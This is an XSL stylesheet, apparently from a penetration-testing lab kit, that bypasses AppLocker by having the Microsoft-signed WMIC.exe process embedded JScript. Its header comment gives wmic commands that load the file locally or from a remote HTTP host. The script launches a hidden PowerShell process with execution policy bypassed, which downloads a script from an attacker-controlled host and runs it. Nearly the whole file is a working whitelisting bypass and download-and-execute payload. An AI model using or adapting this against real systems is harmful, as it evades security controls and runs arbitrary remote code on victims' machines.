<?xml version='1.0'?>
<!--
╔══════════════════════════════════════════════════════════════════════════════╗
║       APPLOCKER BYPASS — WMIC XSL Stylesheet                                ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  WHY THIS WORKS:                                                             ║
║  WMIC.exe can process XSL stylesheets. XSL files can contain JScript        ║
║  code blocks that execute when the stylesheet is processed.                  ║
║  WMIC.exe is Microsoft-signed and typically allowed by AppLocker.            ║
║                                                                              ║
║  EXECUTE (local file):                                                       ║
║    wmic os get /format:"C:\path\to\bypass.xsl"                              ║
║                                                                              ║
║  EXECUTE (remote — downloads XSL from HTTP):                                 ║
║    wmic os get /format:"http://192.168.45.175/bypass.xsl"                   ║
║                                                                              ║
║  CHANGE: Replace 192.168.45.175 with your Kali IP                           ║
║                                                                              ║
║  NOTE: WMIC is deprecated in newer Windows but still present.                ║
║  This may not work on Windows 11 23H2+ where WMIC is removed.              ║
╚══════════════════════════════════════════════════════════════════════════════╝
-->
<stylesheet
  xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt"
  xmlns:user="placeholder"
  version="1.0">
  <output method="text"/>
  <ms:script implements-prefix="user" language="JScript">
  <![CDATA[

  // ============================================================
  // PAYLOAD — Download cradle via PowerShell
  // ============================================================
  // CHANGE this IP to your Kali:
  var LHOST = "192.168.45.175";
  var LPORT = "80";
  var CRADLE = "ps_runner_cradle.ps1";

  var shell = new ActiveXObject("WScript.Shell");

  // Method 1: PowerShell download cradle
  var cmd = "powershell -ep bypass -w hidden -nop -c \"IEX(New-Object Net.WebClient).DownloadString('http://" + LHOST + ":" + LPORT + "/" + CRADLE + "')\"";
  shell.Run(cmd, 0, false);  // 0 = hidden, false = don't wait

  ]]>
  </ms:script>
</stylesheet>
